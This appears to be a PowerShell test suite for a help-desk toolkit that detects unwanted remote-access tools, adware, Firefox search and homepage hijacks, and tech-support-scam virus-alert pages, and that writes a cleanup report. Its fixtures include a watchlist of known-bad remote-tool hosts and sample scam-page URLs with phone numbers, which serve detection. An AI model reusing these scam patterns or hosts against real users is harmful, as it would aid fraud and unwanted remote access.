Assert-Equal (($u43 | ForEach-Object { "$($_.Path) $($_.What)" }) -join '; ') "C:\ProgramData\X\a.exe service 'X'; C:\ProgramData\X\sub\b.exe service 'X'" 'unknown remote tool: starts by itself and is connected to the internet, also through a helper next to it'
Assert-Equal "$(Format-FixedList 'Virus protection (Defender real-time) is OFF')" 'Virus protection switched back on' 'sheet: says what was done, not what was wrong'
Assert-Equal "$(Format-FixedList 'Possible remote tool in C:\ProgramData\X\a.exe')" 'Unknown remote tool removed: a.exe' 'unknown remote tool: on the sheet'
Assert-Equal (@(foreach ($h in '139.59.32.221', '139.59.32.22', 'dr.updateeasy.online', 'updateeasy.online.example') { Test-HostListed $h @($cfg.Watchlist.knownBadHosts) }) -join ' ') 'True False True False' 'known-bad: servers of InfraSync'

# 48b. Firefox: the same rules, other files
$pj = "// Mozilla User Preferences`r`nuser_pref(`"a.b`", `"x\`"y`");`r`nuser_pref(`"browser.startup.homepage`", `"http://quick-search.example.test/|https://mail.google.com/`");`r`nuser_pref(`"c`", 3);`r`n"
$p = ConvertFrom-FirefoxPrefs $pj; Assert-Equal "$($p['a.b']) $($p['c']) $($p['browser.startup.homepage'])" 'x"y 3 http://quick-search.example.test/|https://mail.google.com/' 'firefox: settings read'
Assert-Equal (Edit-FirefoxPref $pj 'browser.startup.homepage') ($pj -replace '(?m)^user_pref\("browser.*\r\n') 'firefox: takes one line out and nothing else'
Assert-Equal (Edit-FirefoxPref (Edit-FirefoxPref $pj 'x.y' '2') 'x.y') $pj 'firefox: a setting put in and taken out again leaves the file as it was'
Assert-Equal "$(Edit-FirefoxPref $pj 'nope')|$(Edit-FirefoxPref $pj 'a')" '|' 'firefox: nothing to change'
# A block with a repeat that reaches into itself: "ab" + 8 more of it, then the last letters as they are
$lz = [Text.Encoding]::ASCII.GetBytes("mozLz40`0") + [BitConverter]::GetBytes([uint32]15) + [byte[]](0x24, 97, 98, 2, 0, 0x50) + [Text.Encoding]::ASCII.GetBytes('END:)')
Assert-Equal (ConvertFrom-MozLz4 $lz) 'ababababababEND:)'.Substring(2) 'firefox: unpacks its own format'
$bad48 = foreach ($b in [byte[]](1, 2, 3), ([byte[]]($lz[0..12] + 97, 98, 9, 0, 0x50)), ([byte[]]$lz[0..15])) { try { [void](ConvertFrom-MozLz4 $b); 'read' } catch { 'refused' } }; Assert-Equal "$bad48" 'refused refused refused' 'firefox: a damaged file is refused'
$eng = ConvertFrom-JsonText '{"version":13,"engines":[{"id":"google","_name":"Google","_isConfigEngine":true},{"id":"abc","_name":"Quick Search","_loadPath":"[user]","_urls":[{"type":"application/x-suggestions+json","template":"https://www.google.com/x"},{"template":"http://quick-search.example.test/s?q={searchTerms}"}]}],"metaData":{"defaultEngineId":"abc"}}'
$s48 = @(ConvertFrom-ChromiumStart @(ConvertTo-ChromiumStart $eng $p)); Assert-Equal (($s48 | ForEach-Object { "$($_.Kind) $($_.Name) $($_.Severity) $($_.On)" }) -join '; ') 'search Quick Search (quick-search.example.test) Medium True; startup quick-search.example.test Medium True' 'firefox: hijacked search and start page'
$eng['metaData']['defaultEngineId'] = 'google'; Assert-Equal "$(@(ConvertFrom-ChromiumStart @(ConvertTo-ChromiumStart $eng @{})).Count) $(@(ConvertFrom-ChromiumStart @(ConvertTo-ChromiumStart $null @{})).Count)" '0 0' 'firefox: its own search, or none known: fine'
$fd = 'C:\Users\Pat\AppData\Roaming\Mozilla\Firefox\Profiles\ab.default-release'
$ff48 = foreach ($x in @('search', 'search.json.mozlz4', ''), @('startup', 'prefs.js', ''), @('quiet', 'prefs.js', ''), @('notifications', 'permissions.sqlite', ''), @('extension', 'extensions.json', "$fd\extensions\a@b.xpi"), @('extension', 'extensions.json', 'C:\Program Files\X\a.xpi'), @('extension', 'extensions.json', "$fd\extensions\..\..\a.xpi")) {
    $i = New-BrowserItem -Kind $x[0] -Id 'x' -Severity 'Medium' -Path $x[2] -On $true; $i.Browser = 'Firefox'; $i.Root = $fd; $i.File = "$fd\$($x[1])"; $g = Get-BrowserFix $i; if ($g) { "$($g.Kind) $($g.Final)" } else { 'none' } }
Assert-Equal ($ff48 -join ',') 'Browser True,Browser True,Browser False,Notify False,Browser True,none,none' 'firefox: fixes, extensions only out of the profile itself'

# 48c. Fake virus alerts in the history. Articles about them and Microsoft's own pages are none.
$alert48 = @(
    @('https://werrx01usa0887.web.core.windows.net/index.html?ph0n=+1-888-555-0100', 'Security Center'), @('https://d1a2b3.cloudfront.net/Win/index.html', 'Microsoft Windows Virus Alert - Error #0x268d3'),
    @('http://192.0.2.7/x/', 'Your computer has been locked'), @('https://alert.example.test/', 'Call Microsoft Support (855) 555-0100'), @('https://x9.ondigitalocean.app/?phone=%2B1%20(877)%20555-0100', ''))
$fine48 = @(@('https://support.microsoft.com/en-us/windows/protect-yourself', 'Protect yourself from tech support scams - Microsoft Support'), @('https://www.google.com/search?q=microsoft+virus+alert+888-555-0100', 'microsoft virus alert 888-555-0100 - Google Search'),
    @('https://www.example.com/blog/how-to-remove-virus-alert', 'How to remove "Microsoft Virus Alert" pop-ups'), @('https://shop.example.com/contact', 'Contact us 800-555-0100'), @('https://docs.github.io/guide', 'Getting started'), @('https://myapp.azurewebsites.net/login', 'Sign in'), @('file:///C:/x.html', 'Virus alert 800-555-0100'), @('', ''))
Assert-Equal "$(@($alert48 | Where-Object { Test-FakeAlert $_[0] $_[1] }).Count) $(@($fine48 | Where-Object { Test-FakeAlert $_[0] $_[1] } | ForEach-Object { $_[0] }))" '5 ' 'fake alerts: the pages, but no articles, searches or ordinary sites'
$at48 = [datetime]'2026-12-01T10:00:00'; $fa48 = New-TimelineEntry -Time $at48 -Source 'Fake virus alert' -User 'Pat' -Item 'Edge' -From 'x.web.core.windows.net' -Message 'Virus' -Key
$st48 = @(Get-IncidentStory -Arrivals @([pscustomobject]@{ Name = 'UltraViewer'; Time = $at48.AddMinutes(20) }) -Timeline @($fa48)); Assert-Equal "$($st48.Count) $($st48[0])" "2 2026-12-01 10:00: a page that looks like a fake virus alert was open in Edge on Pat's account (x.web.core.windows.net). Ask whether somebody called the number on it." 'fake alerts: first in the story'
Assert-Equal "$(@(Get-IncidentStory -Timeline @($fa48)).Count) $(@(Get-IncidentStory -Arrivals @([pscustomobject]@{ Name = 'UltraViewer'; Time = $at48.AddDays(9) }) -Timeline @($fa48)).Count)" '1 1' 'fake alerts: one long before the tool is not the reason'

# 49. The sheet for a PC with adware only
$ad49 = @{ Tools = @([pscustomobject]@{ Key = 'ad-wavebrowser'; Name = 'Wave Browser'; Severity = 'Medium'; Trusted = $false; Pick = $true; Why = 'running now'; InstalledOn = ''; Controller = '' }, [pscustomobject]@{ Key = 'ad-pccleaner'; Name = 'PC Cleaner'; Severity = 'Medium'; Trusted = $false; Pick = $false; Why = ''; InstalledOn = ''; Controller = '' }) }
$l = New-JobReport -Results @((& $whole 'Triage' 60 'Amber' $false @() $ad49)) -Computer 'PC1'
Assert-Equal "$($l -match '<h1>Unwanted software removal</h1>') $($l -match 'To be removed: Wave Browser\.') $($l -match 'Remove Wave Browser\.') $($l -match 'Ask whether PC Cleaner is wanted') $($l -match 'offline')" 'True True True True False' 'sheet: adware found, nothing about remote access'
$c49 = & $whole 'Cleanup' 50 'Green' $false @('ad-wavebrowser'); $c49.Findings = @([pscustomobject]@{ Severity = 'Info'; Category = 'Bookmarks'; Title = 'Wave Browser' })
$l = New-JobReport -Results @((& $whole 'Triage' 60 'Amber' $false @() $ad49), $c49) -Computer 'PC1'
Assert-Equal "$($l -match 'Verify to be sure\.') $($l -match 'Verify the removal\.') $($l -match 'Bookmarks of Wave Browser are on the desktop') $($l -match 'offline|estart')" 'True True True False' 'sheet: adware removed, no restart, where the bookmarks are'
Assert-Equal ((Format-FixedList @('Chrome lets this site send notifications: https://a.test (pat)', 'Chrome lets this site send notifications: https://b.test (pat)', 'Chrome lets every site ask to send notifications (pat)', 'Chrome extension sends every search to q.test: Quick: Find (pat)', 'Edge searches with Quick (q.test) (pat)', 'Proxy set')) -join ' / ') 'Chrome extension removed: Quick: Find (pat) / Hijacked search in Edge removed: Quick (q.test) (pat) / Proxy set / 2 pop-up sites removed / Website notifications turned off in Chrome' 'sheet: one line per extension, only a number for the sites'

# 50. Everything the scan reads has a name of its own: progress, log and result.json use it, and Windows PowerShell can't read a result with an empty name
$src50 = [IO.File]::ReadAllText((Join-Path $root 'RMM-Triage.ps1')); $line50 = [regex]::Match($src50, '(?ms)^\$labels = @\{(.+?)^Write-ToolkitProgress').Groups[1].Value
$name50 = @{}; foreach ($m in [regex]::Matches($line50, "(\w+) = '([^']+)'")) { $name50[$m.Groups[1].Value] = $m.Groups[2].Value }
$work50 = @((Get-ToolSnapshotWork).Keys) + @([regex]::Matches($src50, "\`$work\['(\w+)'\]") | ForEach-Object { $_.Groups[1].Value } | Select-Object -Unique)
Assert-Equal "$($work50.Count -gt 30) $(@($work50 | Where-Object { -not $name50[$_] }) -join ' ') $(@($name50.Values | Select-Object -Unique).Count -eq $name50.Count)" 'True  True' 'scan: every part that is read has its own name'

# 51. Reading a Windows log without the messages gives the same entries as Get-WinEvent, and nothing for a log that isn't there
if ($env:OS -eq 'Windows_NT') {
    $from51 = (Get-Date).AddDays(-30); $a51 = @(Get-WinEvent -FilterHashtable @{ LogName = 'System'; Id = 7036, 7040, 6005, 6013, 1; StartTime = $from51 } -MaxEvents 200 -ErrorAction SilentlyContinue | Group-Object Id | Sort-Object Count)[-1].Group
    $b51 = @(Read-LogEvent 'System' $a51[0].Id -Since $from51 -Max $a51.Count)
    Assert-Equal "$($a51.Count -gt 0) $(($b51 | ForEach-Object { $_.RecordId }) -join ' ') $(@(Read-LogEvent 'No-Such-Log/Here' 1 -Since $from51).Count) $(@(Read-LogEvent 'System' $a51[0].Id -Since (Get-Date).AddDays(1)).Count)" "True $(($a51 | ForEach-Object { $_.RecordId }) -join ' ') 0 0" 'log entries without their messages: the same ones, newest first'
}

# 52. Defender may not answer for a moment
$n52 = @{ A = 0; B = 0 }; Invoke-Patiently { $n52.A++; if ($n52.A -lt 3) { throw 'busy' } } 0
$e52 = try { Invoke-Patiently { $n52.B++; throw 'gone' } 0; '' } catch { "$_" }
Assert-Equal "$($n52.A) $($n52.B) $e52" '3 5 gone' 'Defender: tried again until it answers, five times at most'

if ($fail) { Write-Host "`n$fail test(s) failed\" -ForegroundColor Red; exit 1 } else { Write-Host "`nAll tests passed" -ForegroundColor Green }
